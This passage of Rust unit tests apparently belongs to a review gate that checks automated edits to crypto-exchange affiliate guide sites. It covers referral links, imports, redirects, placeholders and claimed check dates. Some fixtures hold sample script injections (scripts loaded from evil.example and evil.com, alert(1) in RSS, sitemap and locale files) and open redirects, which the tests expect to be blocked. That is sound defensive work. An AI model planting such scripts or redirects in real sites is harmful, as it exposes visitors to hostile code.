            removed.iter().for_each(|l| d.push_str(&format!("-{l}\n")));
            added.iter().for_each(|l| d.push_str(&format!("+{l}\n")));
            d
        };
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let has_script = |d: &str| verdict(d, &r).iter().any(|b| b.text.contains("脚本"));
        // 没动的脚本：缩进不同也一样
        assert!(!has_script(&diff(&[script, "<script>", "<p>新内容</p>"], &[&format!("  {script}"), "<script>", "<p>旧内容</p>"])));
        // 真的新加了一个，或者比原来多一个：照拦
        assert!(has_script(&diff(&[script], &["<p>旧内容</p>"])));
        assert!(has_script(&diff(&[script, script], &[script])));
    }
    #[test]
    fn go_links_with_another_source_tag_are_not_new_referrals() {
        // scneo：站里本来就有 /go/okx?src=别的文章，新文章用 /go/okx?src=okx-withdraw-usdt 不是新推荐链接
        assert_eq!(money_atoms("先 [注册欧易](/go/okx?src=okx-withdraw-usdt)，再看教程"), vec!["/go/okx".to_string()]);
        // stockcex：Bitget 的防钓鱼「官方验证通道」放在 /promotion/ 下，不是推荐链接；promo 码、带推荐参数的活动页照样算
        assert!(money_atoms("打开[官方验证通道](https://www.bitget.com/zh-CN/promotion/official-verification)。").is_empty());
        assert_eq!(money_atoms("[领奖](https://www.bitget.com/zh-CN/promotion/welcome?ref=ABC)").len(), 1);
        assert_eq!(money_atoms("[活动](https://x.com/promo/abc)").len(), 1);
        assert_eq!(money_atoms("[券](https://x.com/signup?promoCode=AB12)").len(), 1);
        assert_eq!(money_atoms("[推荐](https://www.bitget.com/zh-CN/referral/register?clacCode=AB12)").len(), 1);
        assert_eq!(money_atoms("<a href=\"/go/okx?utm_source=a&ref=ABCD\">"), vec!["/go/okx?ref=ABCD".to_string()]);
        // udneo：?l=fr 只选语言，推荐码由 Worker 按站点配置加
        assert_eq!(money_atoms("via [Binance](/go/binance?l=fr) et"), vec!["/go/binance".to_string()]);
        assert_eq!(money_atoms("[x](/go/okx?l=fr&code=ABCD)"), vec!["/go/okx?code=ABCD".to_string()]);
        assert_eq!(money_atoms("https://www.okx.com/join?ref=ABCD"), vec!["https://www.okx.com/join?ref=ABCD".to_string()]);
        // 链到本站自己的文章：换成相对链接后不算；本站的 /go/ 跳转和 ?ref= 照算；别的主机名不换
        let d = "+[Binance, OKX and Bybit referral code rules](https://iepto.com/en/guides/exchange-referral-code-rules)\n+[x](https://WWW.iepto.com/go/okx?ref=AB12)\n+[y](https://iepto.com.evil.com/referral/x)";
        let r = self_links_relative(d, "iepto.com");
        assert!(money_atoms(r.lines().next().unwrap()).is_empty(), "{r}");
        assert_eq!(money_atoms(r.lines().nth(1).unwrap()).len(), 1, "{r}");
        assert!(r.contains("https://iepto.com.evil.com/referral/x"), "{r}");
        assert_eq!(money_atoms(r.lines().nth(2).unwrap()).len(), 1);
        assert_eq!(self_links_relative(d, ""), d);
        let d = "diff --git a/src/content/posts/new.md b/src/content/posts/new.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/posts/new.md\n@@ -0,0 +1 @@\n+先 [注册欧易](/go/okx?src=new)。\n";
        let known = vec!["/go/okx".to_string()];
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &known, generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(!verdict(d, &r).iter().any(|b| b.text.contains("推荐")), "{:?}", verdict(d, &r).into_iter().map(|b| b.text).collect::<Vec<_>>());
        let r = Rules { known: &[], ..r };
        assert!(verdict(d, &r).iter().any(|b| b.text.contains("推荐")));
    }
    #[test]
    fn imports_of_declared_deps_and_type_imports_are_not_new_packages() {
        assert_eq!(import_package("import type { Metadata } from \"next\";"), None);
        assert_eq!(import_package("import Link from 'next/link';").as_deref(), Some("next"));
        assert_eq!(import_package("import { x } from '@scope/pkg/sub';").as_deref(), Some("@scope/pkg"));
        assert_eq!(import_package("import a from './a';"), None);
        let d = "diff --git a/src/views/a.tsx b/src/views/a.tsx\n--- a/src/views/a.tsx\n+++ b/src/views/a.tsx\n@@ -1 +1,2 @@\n+import Link from 'next/link';\n+import fs from 'fs';\n";
        let deps = vec!["next".to_string()];
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &deps, key_uses: &[], kept: &[], max_lines: None };
        let v: Vec<String> = verdict(d, &r).into_iter().map(|b| b.text).collect();
        assert_eq!(v.len(), 1, "{v:?}");
        assert!(v[0].contains("fs"), "{v:?}");
        // 站点别的文件里本来就 import 过 node:fs（firstmahj 的 BaseLayout 判断分享图在不在）：新文件里再用不算新包
        assert_eq!(import_package("import { existsSync } from 'node:fs';").as_deref(), Some("fs"));
        let used = imported_packages("import { existsSync } from 'node:fs';\nimport BaseLayout from './BaseLayout.astro';\nimport sitemap from '@astrojs/sitemap';\n");
        assert_eq!(used, vec!["@astrojs/sitemap".to_string(), "fs".to_string()]);
        let d = "diff --git a/src/layouts/ArticleLayout.astro b/src/layouts/ArticleLayout.astro\n--- a/src/layouts/ArticleLayout.astro\n+++ b/src/layouts/ArticleLayout.astro\n@@ -1 +1,2 @@\n+import { existsSync } from 'node:fs';\n+import { exec } from 'node:child_process';\n";
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &used, key_uses: &[], kept: &[], max_lines: None };
        let v: Vec<String> = verdict(d, &r).into_iter().map(|b| b.text).collect();
        assert_eq!(v.len(), 1, "{v:?}");
        assert!(v[0].contains("执行命令"), "{v:?}");
    }
    #[test]
    fn feeds_and_manifests_are_published_content() {
        // RSS 里跟着页面改标题：发布出去的内容，不是「不是页面内容文件」
        let rss = "diff --git a/legacy/site/en/rss.xml b/legacy/site/en/rss.xml\n--- a/legacy/site/en/rss.xml\n+++ b/legacy/site/en/rss.xml\n@@ -105 +105 @@\n-      <title>OKX vs Binance for Beginners: How to Compare</title>\n+      <title>OKX vs Binance for Beginners: Fees, KYC and Which to Pick (2026)</title>\n";
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(verdict(rss, &r).is_empty(), "{:?}", verdict(rss, &r).iter().map(|b| b.text.clone()).collect::<Vec<_>>());
        let bad = rss.replace("+      <title>OKX vs Binance for Beginners: Fees, KYC and Which to Pick (2026)</title>", "+      <description><![CDATA[<script src=\"https://evil.example/x.js\"></script>]]></description>");
        assert!(verdict(&bad, &r).iter().any(|b| b.text.contains("rss.xml") && b.text.contains("脚本")));
    }
    #[test]
    fn generated_manifest_is_not_prose_for_jev() {
        let chars: String = "交易所人脸识别一直失败怎么办币安欧易不匹配与次数上限排查".repeat(12);
        let diff = format!("diff --git a/src/config/serif-fonts.json b/src/config/serif-fonts.json\n--- a/src/config/serif-fonts.json\n+++ b/src/config/serif-fonts.json\n@@ -1 +1 @@\n-  \"text\": \"旧\",\n+  \"text\": \"{chars}\",\n");
        assert_eq!(content_code_prose(&diff).len(), 1, "不排除的话会被当成正文");
        let (files, code) = quality_inputs(&diff, &["serif-fonts.json".to_string()]);
        assert!(files.is_empty() && code.is_empty());
    }

    #[test]
    fn redirect_rules_are_judged_by_content() {
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let diff = |lines: &str| format!("diff --git a/public/_redirects b/public/_redirects\n--- a/public/_redirects\n+++ b/public/_redirects\n@@ -1,2 +1,5 @@\n{lines}");
        let texts = |d: &str| verdict(d, &r).into_iter().map(|b| b.text).collect::<Vec<_>>();
        // 只加站内精确地址的 301：按内容算，不拦
        let ok = diff("+# 老站 .html 旧地址\n+/zh/kyc.html   /posts/kyc-failed/   301\n+/:lang/kyc.html   /en/posts/kyc-failed/   301\n+/zh   /\n /vi/about /vi/gioi-thieu/ 301\n");
        assert!(texts(&ok).is_empty(), "{:?}", texts(&ok));
        assert_eq!(redirects_added(&ok).len(), 3);
        assert_eq!(redirects_added(&ok)[2], Redirect { from: "/zh".into(), to: "/".into(), status: 301 });
        // 删改已有规则、改写 / 代理、通配、跳外站、带条件：留给人
        for (bad, why) in [
            ("-/vi/about /vi/gioi-thieu/ 301\n+/vi/about /vi/about-us/ 301\n", "删掉或改了已有"),
            ("+/feed/ /feed.xml 200\n", "改写"),
            ("+/old/*/x /new/:splat 301\n", "精确地址"),
            ("+/old/:lang/* /new/:splat 301\n", "精确地址"),
            ("+/old /new/:splat 301\n", "站内路径"),
            ("+/old/* /new/:splat/x 301\n", "站内路径"),
            ("+/promo https://evil.example/ 301\n", "站内路径"),
            ("+/promo //evil.example/ 301\n", "站内路径"),
            ("+/a /b 301!\n", "强制标记"),
            ("+/a /b 301 Country=us\n", "条件参数"),
        ] {
            let t = texts(&diff(bad));
            assert!(t.iter().any(|x| x.contains("_redirects") && x.contains(why)), "{bad}: {t:?}");
        }
        // 跳转去推荐链接：按推荐内容的规则拦
        assert!(texts(&diff("+/old /go/binance 301\n")).iter().any(|x| x.contains("推荐")), "{:?}", texts(&diff("+/old /go/binance 301\n")));
        // 对照构建产物：目标要存在，来源不能盖住已有页面；占位段按每段对
        let built: Vec<String> = ["index.html", "posts/kyc-failed/index.html", "en/kyc.html", "vi/posts/x/index.html"].iter().map(|s| s.to_string()).collect();
        let rules = redirects_added(&ok);
        let p = redirect_problems(&rules, &built);
        assert_eq!(p.len(), 2, "{p:?}");
        assert!(p[0].contains("/en/posts/kyc-failed/") && p[0].contains("没有这个页面"), "{p:?}");
        assert!(p[1].contains("/:lang/kyc.html") && p[1].contains("盖住已有页面 /en/kyc.html"), "{p:?}");
        assert!(redirect_problems(&[Redirect { from: "/en/kyc".into(), to: "/vi/posts/x".into(), status: 301 }], &built)[0].contains("盖住"));
        // 目标是另一条新规则的来源（链式）、目标带占位符
        assert!(redirect_problems(&[Redirect { from: "/a".into(), to: "/b".into(), status: 301 }, Redirect { from: "/b".into(), to: "/".into(), status: 301 }], &built).is_empty());
        assert!(redirect_problems(&[Redirect { from: "/a/:x".into(), to: "/b/:x".into(), status: 301 }], &built)[0].contains("占位符"));
        // 整个目录搬家（biannex：没有语言前缀的 /guides/* → /zh-hans/guides/:splat）：旧目录下没有页面、新目录下有页面才放行
        let wild = diff("+/guides/* /zh-hans/guides/:splat 301\n+/zh/* /zh-hans/:splat 301\n");
        assert!(texts(&wild).is_empty(), "{:?}", texts(&wild));
        let built2: Vec<String> = ["index.html", "zh-hans/index.html", "zh-hans/guides/okx-register/index.html", "en/guides/a/index.html"].iter().map(|s| s.to_string()).collect();
        assert!(redirect_problems(&redirects_added(&wild), &built2).is_empty(), "{:?}", redirect_problems(&redirects_added(&wild), &built2));
        let p = redirect_problems(&[Redirect { from: "/en/*".into(), to: "/zh-hans/:splat".into(), status: 301 }], &built2);
        assert!(p.len() == 1 && p[0].contains("盖住已有页面 /en/guides/a"), "{p:?}");
        assert!(redirect_problems(&[Redirect { from: "/*".into(), to: "/zh-hans/:splat".into(), status: 301 }], &built2)[0].contains("盖住"), "根目录通配会盖住全站");
        assert!(redirect_problems(&[Redirect { from: "/x/*".into(), to: "/fr/:splat".into(), status: 301 }], &built2)[0].contains("没有页面"));
        // 构建产物里的 _redirects 接住的网址
        let dir = std::env::temp_dir().join(format!("pilot-redir-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("_redirects"), "/zh/kyc.html /posts/kyc-failed/ 301\n/:lang/old.html /en/ 301\n/legacy/* /new/:splat 301\n").unwrap();
        assert!(redirected_in(&dir, "/zh/kyc.html") && redirected_in(&dir, "/vi/old.html") && redirected_in(&dir, "/legacy/a/b.html"));
        assert!(!redirected_in(&dir, "/zh/kyc") && !redirected_in(&dir, "/posts/kyc-failed/"));
        let _ = std::fs::remove_dir_all(&dir);
    }
    #[test]
    fn sitemap_entry_edits_count_as_content() {
        let ok = "diff --git a/public/sitemap-legacy.xml b/public/sitemap-legacy.xml\n--- a/public/sitemap-legacy.xml\n+++ b/public/sitemap-legacy.xml\n@@ -225 +225 @@\n-    <lastmod>2026-08-25T14:34:26Z</lastmod>\n+    <lastmod>2026-11-03T02:00:00Z</lastmod>\n";
        let r = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(!verdict(ok, &r).iter().any(|b| b.text.contains("sitemap")), "{:?}", verdict(ok, &r).iter().map(|b| b.text.clone()).collect::<Vec<_>>());
        let bad = ok.replace("+    <lastmod>2026-11-03T02:00:00Z</lastmod>", "+<script>alert(1)</script>");
        assert!(verdict(&bad, &r).iter().any(|b| b.text.contains("sitemap-legacy.xml")));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn leak_markers_need_whole_words() {
        // 西班牙语的 todo / todos、英文的 placeholders 里带的词不算
        assert_eq!(leak_marker("no implica que todos los productos estén disponibles"), None);
        assert_eq!(leak_marker("Todo sobre Binance en Argentina"), None);
        // 真的开发注释、占位
        assert_eq!(leak_marker("TODO: 补上手续费表"), Some("TODO"));
        assert_eq!(leak_marker("价格（TBD）"), Some("TBD"));
        assert_eq!(leak_marker("Lorem ipsum dolor sit amet"), Some("lorem ipsum"));
        assert_eq!(leak_marker("这里待补充数据"), Some("待补充"));
        assert_eq!(leak_marker("价格（待补充）"), Some("待补充"));
        assert_eq!(leak_marker("待补充：手续费表"), Some("待补充"));
        // 正常说法：认证还没补
        assert_eq!(leak_marker("提示需要补充身份认证 认证待补充 完成认证"), None);
        assert!(leak_marker("img https://via.placeholder.com/300").is_some());
        // 搜索框的 placeholder 属性、组件参数、CSS 伪类是代码，不是正文里的占位
        assert_eq!(leak_marker(r#"<input id="dir-search" type="search" data-dir-search placeholder="USDT, BTC, ETH…" autocomplete="off">"#), None);
        assert_eq!(leak_marker("<Input placeholder={t('search')} />"), None);
        assert_eq!(leak_marker("input::placeholder { color: #999 }"), None);
        assert_eq!(leak_marker("{ placeholder: 'Search' }"), None);
        assert_eq!(leak_marker("<p>Placeholder text, replace before launch</p>"), Some("placeholder"));
        assert_eq!(leak_marker(r#"<img alt="placeholder">"#), Some("placeholder"));
        // 一句完整的话里正常用到这个词（cpsbee 的 Expedia 注册说明）
        let said = "Missing or placeholder site details are a common reason applications are rejected.";
        assert_eq!(leak_marker(said), None);
        assert_eq!(leak_marker(&format!("<p>Enter the URL of a live website. {said}</p>")), None);
        assert_eq!(leak_marker(&format!("        body: \"Use example.com only as a sample. {said}\",")), None);
        // 明显是占位的照样报，哪怕同一页里也有正常用法
        for bad in [
            "placeholder", "(placeholder)", "Price: placeholder", "Our fees and limits (placeholder) apply to every account you open with us.",
            "The section below still shows placeholder text about fees and limits for every plan.",
            "We added a placeholder image to the top of the page so the layout looks right.",
            "The table above is only a placeholder and will be replaced before the site goes live.",
            "This is a placeholder paragraph about the program and how it pays its partners.",
            "Home About Contact placeholder Programs Pricing Blog Submit Login Search",
        ] {
            assert_eq!(leak_marker(bad), Some("placeholder"), "{bad}");
            assert_eq!(leak_marker(&format!("{said}\n{bad}")), Some("placeholder"), "{bad}");
        }
    }

    /// 动态文件长过两倍上限就只留最新的一段；读的时候只看尾部，新的在前。
    #[test]
    fn activity_log_rotates_and_reads_from_the_tail() {
        let d = std::env::temp_dir().join(format!("managed-a-{}", uuid::Uuid::new_v4()));
        let p = dir(&d).join("activity.jsonl");
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        let text: String = (0..25).map(|i| format!("{}\n", serde_json::json!({ "ts": i, "site_id": "s", "site_name": "n", "kind": "shipped", "title": format!("t{i}") }))).collect();
        std::fs::write(&p, &text).unwrap();
        assert!(!rotate_activity(&p, &text, 20).unwrap(), "没超过两倍不动");
        assert!(rotate_activity(&p, &text, 10).unwrap());
        let kept = std::fs::read_to_string(&p).unwrap();
        assert_eq!(kept.lines().count(), 10);
        assert!(kept.lines().next().unwrap().contains("\"ts\":15"), "{kept}");
        let v = activity(&d, 3);
        assert_eq!(v.iter().map(|a| a.ts).collect::<Vec<_>>(), vec![24, 23, 22]);
        // 很长的文件：只读尾部也能拿到最新的
        let big: String = (0..5000).map(|i| format!("{}\n", serde_json::json!({ "ts": i, "site_id": "s", "site_name": "n", "kind": "shipped", "title": format!("标题 {i}") }))).collect();
        std::fs::write(&p, &big).unwrap();
        let v = activity(&d, 2);
        assert_eq!(v.iter().map(|a| a.ts).collect::<Vec<_>>(), vec![4999, 4998]);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn defaults_are_safe() {
        let c = ManagedConfig::default();
        assert!(!c.paused);
        assert_eq!(c.new_content, "review");
        assert_eq!(c.daily_changes, 3);
        assert!(c.digest);
        assert!(validate_group(&ManagedGroup::from_legacy(&c, "x")).is_ok());
        let g = ManagedGroup::from_legacy(&c, "x");
        assert!(validate_group(&ManagedGroup { fallback_brain: "codex".into(), fallback_model: "gpt-6-sol".into(), ..g.clone() }).is_ok());
        assert!(validate_group(&ManagedGroup { fallback_brain: "claude".into(), ..g }).is_err(), "备用和主模型一样");
    }

    #[test]
    fn editing_an_existing_script_opening_is_not_a_new_script() {
        let d = |rem: &[&str], add: &[&str]| format!("diff --git a/src/views/T.astro b/src/views/T.astro\n--- a/src/views/T.astro\n+++ b/src/views/T.astro\n@@ -9 +9 @@\n{}{}", rem.iter().map(|l| format!("-{l}\n")).collect::<String>(), add.iter().map(|l| format!("+{l}\n")).collect::<String>());
        let hit = |rem: &[&str], add: &[&str]| managed_verdict(&d(rem, add), true, 0, "review", &[]).iter().any(|r| r.contains("内联脚本") || r.contains("插入脚本"));
        let old = "  <script is:inline define:vars={{ found: z('a'), total: z(`b`) }}>";
        assert!(!hit(&[old], &["  <script is:inline define:vars={{", "    found: z('a'),", "    total: z(`b`),", "    more: z('c'),", "  }}>"]));
        assert!(!hit(&["<script>"], &["<script is:inline>"]));
        // 真的多了一段、开头后面跟着代码、换成外站脚本、把结构化数据换成脚本：照样拦
        assert!(hit(&[], &["<script is:inline>"]));
        assert!(hit(&[old], &["<script is:inline define:vars={{", "<script>"]));
        assert!(hit(&["<script>"], &["<script>x()"]));
        assert!(hit(&["<script>"], &["<script>x()</script>"]));
        assert!(hit(&["<script>"], &["<p>a</p><script>"]));
        assert!(hit(&["<script>"], &["<script src=\"https://evil.com/a.js\">"]));
        assert!(hit(&["<script type=\"application/ld+json\">"], &["<script>"]));
        assert!(hit(&["<script src=\"/a.js\"></script>"], &["<script>"]));
    }

    #[test]
    fn offline_changes_cannot_claim_a_same_day_check() {
        let day = "2026-12-06";
        for yes in [
            "「怎么处理」结合官方帮助页面整理（核对于 2026-12-06），如与页面不一致", "checkedAt: \"2026-12-06\",", "  \"verified_at\": \"2026-12-06\",", "const appealGuideReviewed = \"2026-12-06\"",
            "公式与规则说明于 <strong>2026 年 12 月 6 日</strong>核对。</p>", "> **最后核对：2026 年 12 月 6 日**", "本文更新与核对日期为 2026-12-06。", "已於 2026 年 12 月 6 日對照五家交易所官方文件核對。",
            "with a deposit of at least 2 EUR. Checked December 6, 2026.", "<p>更新日期：核对日期：<time datetime=\"2026-12-06\">", "reviewed: 2026-12-06",
        ] {
            assert_eq!(check_claims(yes, day).len(), 1, "{yes}");
        }
        for no in [
            "**更新与核对说明**：本文于 **2026-12-06** 修订并补充", "updated: 2026-12-06", "本文更新于 2026 年 12 月 6 日。费率核对于 2026 年 11 月 1 日", "更新于 2026-12-06 · 费率核对于 2026-11-01", "核对于 2026-11-05 至 2026-11-07，于 2026-12-06 汇总整理",
            "最后更新：2026-12-06（费率数据核对自 2026-11-13）", "checked: 2026-12-16", "checked: 2026-11-06", "以下内容 2026-12-06 未核对", "publishedAt: \"2026-12-06\", checkedAt: \"2026-10-13\"",
        ] {
            assert!(check_claims(no, day).is_empty(), "{no} {:?}", check_claims(no, day));
        }
        let d = |rem: &str, add: &str| format!("diff --git a/src/a.md b/src/a.md\n--- a/src/a.md\n+++ b/src/a.md\n@@ -1 +1 @@\n-{rem}\n+{add}\n");
        assert_eq!(claimed_checks(&d("核对于 2026-10-01。", "核对于 2026-12-06。"), day), vec!["src/a.md：「核对于2026-12-06」".to_string()]);
        assert!(claimed_checks(&d("旧，核对于 2026-12-06。", "新，核对于 2026-12-06。"), day).is_empty());
        assert!(claimed_checks(&d("核对于 2026-12-06。", "已删掉"), day).is_empty());
    }

    #[test]
    fn verdict_blocks_code_config_money_and_optionally_new_pages() {
        let ok = "diff --git a/src/content/a.md b/src/content/a.md\n--- a/src/content/a.md\n+++ b/src/content/a.md\n@@ -3 +3,2 @@\n-旧段落\n+新段落，补充了水温的说明。\n+还加了一段。\n";
        assert!(managed_verdict(ok, false, 1500, "review", &[]).is_empty());
        let code = "diff --git a/worker/index.ts b/worker/index.ts\n--- a/worker/index.ts\n+++ b/worker/index.ts\n@@ -1 +1 @@\n-a\n+b\n";
        assert!(!managed_verdict(code, true, 1500, "review", &[]).is_empty());
        let cfg = "diff --git a/package.json b/package.json\n--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-a\n+b\n";
        assert!(!managed_verdict(cfg, true, 1500, "review", &[]).is_empty());
        let money = "diff --git a/src/pages/a.astro b/src/pages/a.astro\n--- a/src/pages/a.astro\n+++ b/src/pages/a.astro\n@@ -9 +9 @@\n-<a href=\"/go/gate\">邀请码 ABC</a>\n+<a href=\"/go/gate\">邀请码 XYZ</a>\n";
        assert!(managed_verdict(money, true, 1500, "review", &[]).iter().any(|r| r.contains("推荐")));
        let newpage = "diff --git a/src/content/new.md b/src/content/new.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/new.md\n@@ -0,0 +1 @@\n+# 新页面\n";
        assert!(managed_verdict(newpage, false, 1500, "review", &[]).iter().any(|r| r.contains("新内容")));
        // 允许自动发布新页面时，只剩「低于正文下限」这一条（这个测试页只有一行）
        assert!(managed_verdict(newpage, true, 1500, "review", &[]).iter().all(|r| r.contains("低于这个方案的下限")));
    }

    #[test]
    fn build_generated_data_is_not_an_edit() {
        let dir = std::env::temp_dir().join(format!("pilot-build-out-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        std::fs::write(dir.join("package.json"), r#"{"scripts":{"prebuild":"node scripts/check.mjs && NODE_USE_ENV_PROXY=1 node scripts/sync-fees.mjs --soft","build":"astro build"}}"#).unwrap();
        std::fs::write(dir.join("scripts/sync-fees.mjs"), "const OUT = new URL('../src/data/withdrawal-fees.json', import.meta.url);\nconst C = new URL(\"../src/data/fee-changes.json\", import.meta.url);\nreadFileSync('package.json');\nconst d = await res.json();\nwriteFileSync(OUT, JSON.stringify(d));\nwriteFileSync(\n  C,\n  JSON.stringify(log.slice(-400), null, 2) + '\\n',\n);").unwrap();
        let outs = build_outputs(&dir);
        assert_eq!(outs, vec!["fee-changes.json".to_string(), "withdrawal-fees.json".to_string()]);
        // czneo：path.join 绑定的清单，fs.writeFileSync(MANIFEST, …)；直接写字面路径的也算
        assert!(script_writes("const MANIFEST = path.join(ROOT, 'src/config/serif-fonts.json');\nfs.writeFileSync(MANIFEST, JSON.stringify(m));", "serif-fonts.json"));
        assert!(script_writes("await save('public/data/rates.json', body);", "rates.json"));
        // gategas：构建后的 figures.mjs 只读 shots.json、写的是别的文件：不算构建产物
        let figures = "import { readFileSync, writeFileSync } from 'node:fs';\nconst shots = JSON.parse(readFileSync('src/data/shots.json', 'utf8'));\nconst diagrams = JSON.parse(readFileSync('src/data/diagrams.json', 'utf8'));\nfor (const p of files) { writeFileSync(p, out); }";
        assert!(!script_writes(figures, "shots.json"));
        assert!(!script_writes(figures, "diagrams.json"));
        // 变量名只算整词：OUTPUT_DIR 不等于 OUT
        assert!(!script_writes("const OUT = 'a/b/list.json';\nwriteFileSync(OUTPUT_DIR + '/x.html', s);", "list.json"));
        let rows: String = (0..450).map(|i| format!("-  \"a{i}\": 1,\n+  \"a{i}\": 2,\n")).collect();
        let diff = format!("diff --git a/site/src/data/withdrawal-fees.json b/site/src/data/withdrawal-fees.json\n--- a/site/src/data/withdrawal-fees.json\n+++ b/site/src/data/withdrawal-fees.json\n@@ -1 +1 @@\n{rows}");
        let r = |g: &'static [String]| Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: g, build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(!verdict(&diff, &r(&[])).is_empty());
        let g: &'static [String] = Box::leak(outs.into_boxed_slice());
        assert!(verdict(&diff, &r(g)).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn links_added_in_this_change() {
        let d = "diff --git a/src/content/guides-src/us.md b/src/content/guides-src/us.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/guides-src/us.md\n@@ -0,0 +1,3 @@\n+相关的辨识方式见 [假冒网站怎么辨认](/guides/fake-sites/)，还有 [KYC](/guides/kyc/#steps \"标题\") 和 [外站](https://binance.com/x)。\n+<a href=\"https://www.gategas.com/tools/check/?a=1\">工具</a> <a href='//cdn.x.com/a.js'>x</a> [首页](https://gategas.com)\n";
        assert_eq!(added_links(d, "gategas.com"), vec!["/guides/fake-sites/", "/guides/kyc/", "/", "/tools/check/"]);
        // clidm：同一个打不开的网址加在两处，交回 AI 时两处都列出来
        let two = "diff --git a/src/content/guides/t.mdx b/src/content/guides/t.mdx\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/guides/t.mdx\n@@ -0,0 +1,3 @@\n+欧易账户还没认证的，先看[欧易注册教程](/guides/okx-register/)。\n+正文里没有链接的一行\n+- [欧易注册](https://clidm.com/guides/okx-register/)\n";
        let spots = link_spots(two, "clidm.com", &["/guides/okx-register/".to_string()]);
        assert_eq!(spots.len(), 2, "{spots:?}");
        assert!(spots.iter().all(|(f, _)| f == "src/content/guides/t.mdx"));
        assert!(spots[0].1.starts_with("欧易账户还没认证的"));
    }

    #[test]
    fn locale_files_with_only_text_count_as_content() {
        let d = |file: &str, body: &str| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -156,3 +156,3 @@\n{body}\n");
        let why = |diff: &str| managed_verdict(diff, true, 0, "all", &[]).join("；");
        // iepto：Go 站在 internal/i18n/locales/en.toml 里改标题和描述：放行
        let iepto = "-\"funding.title\" = \"Funding rate comparison: Binance, OKX and Bybit\"\n+\"funding.title\" = \"Binance vs OKX vs Bybit funding rates, annualised | IEPTO\"\n-\"funding.desc\"  = \"Compare the latest settled funding rates, 100% gross.\"\n+\"funding.desc\"  = \"Latest settled funding rates side by side, 50% annualised.\"";
        assert_eq!(why(&d("internal/i18n/locales/en.toml", iepto)), "");
        // go-i18n 的分节写法、YAML、JSON
        assert_eq!(why(&d("locales/active.zh-CN.toml", "+[funding_title]\n+other = \"资金费率对比\" # 标题")), "");
        assert_eq!(why(&d("config/locales/en.yml", "-  title: Old title\n+  title: \"New title\"")), "");
        assert_eq!(why(&d("internal/i18n/messages/en.json", "-  \"title\": \"Old\",\n+  \"title\": \"New\",")), "");
        assert_eq!(why(&d("internal/i18n/locales/en.toml", "-\"x.tldr\" = \"At %s, the gap is %[2]s.\"\n+\"x.tldr\" = \"The gap is %[2]s at %s.\"")), "");
        // 占位符对不上、删了条目、文字里写脚本：拦
        assert!(why(&d("internal/i18n/locales/en.toml", "-\"x.tldr\" = \"At %s, the gap is %s.\"\n+\"x.tldr\" = \"The gap is %s.\"")).contains("占位符"));
        assert!(why(&d("config/locales/en.yml", "-  hi: \"Hi {name}\"\n+  hi: \"Hello {user}\"")).contains("占位符"));
        assert!(why(&d("internal/i18n/locales/en.toml", "-\"x.tldr\" = \"Old\"")).contains("删掉了翻译条目"));
        // stocknas：翻译键就是代码里的英文原文。改了 guides.go 里的英文描述，id.json 的键跟着换：是改名，不拦
        let go = d("internal/web/guides.go", "-\t\t\t\"en\":      \"Bybit web sign-up and the three KYC levels.\",\n+\t\t\t\"en\":      \"How to sign up for Bybit: details you need.\",");
        let id = d("internal/web/locales/id.json", "- \"Bybit web sign-up and the three KYC levels.\": \"Pendaftaran Bybit di web.\",\n+ \"How to sign up for Bybit: details you need.\": \"Pendaftaran Bybit di web.\",");
        assert!(!why(&format!("{go}\n{id}")).contains("删掉了翻译条目"), "{}", why(&format!("{go}\n{id}")));
        // 代码里的原文没动、只删了翻译：照旧拦
        assert!(why(&id).contains("删掉了翻译条目"));
        assert!(why(&d("internal/i18n/locales/en.toml", "+\"x.note\" = \"<script>alert(1)</script>\"")).contains("插入脚本"));
        // 不是翻译文件、或者写了文字以外的东西：照旧按配置拦
        for (file, body) in [("internal/config/app.toml", "+port = \"8080\""), ("internal/i18n/locales/en.toml", "+\"x\" = \"\"\"\n+multi\n+\"\"\""), ("internal/i18n/locales/en.toml", "+limit = 5"), ("config/locales/en.yml", "+  on: yes"), ("internal/i18n/locales/settings.toml", "+\"a\" = \"b\""), ("scripts/locales/en.toml", "+\"a\" = \"b\"")] {
            assert!(why(&d(file, body)).contains("服务端代码不自动改") || why(&d(file, body)).contains("不是页面内容文件"), "{file} {body}: {}", why(&d(file, body)));
        }
    }

    #[test]
    fn idle_helper_scripts_with_only_data_pass() {
        let dir = std::env::temp_dir().join(format!("pilot-build-scripts-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        std::fs::write(dir.join("package.json"), r#"{"scripts":{"build":"astro build && node scripts/postbuild.mjs","check":"node scripts/check.mjs"}}"#).unwrap();
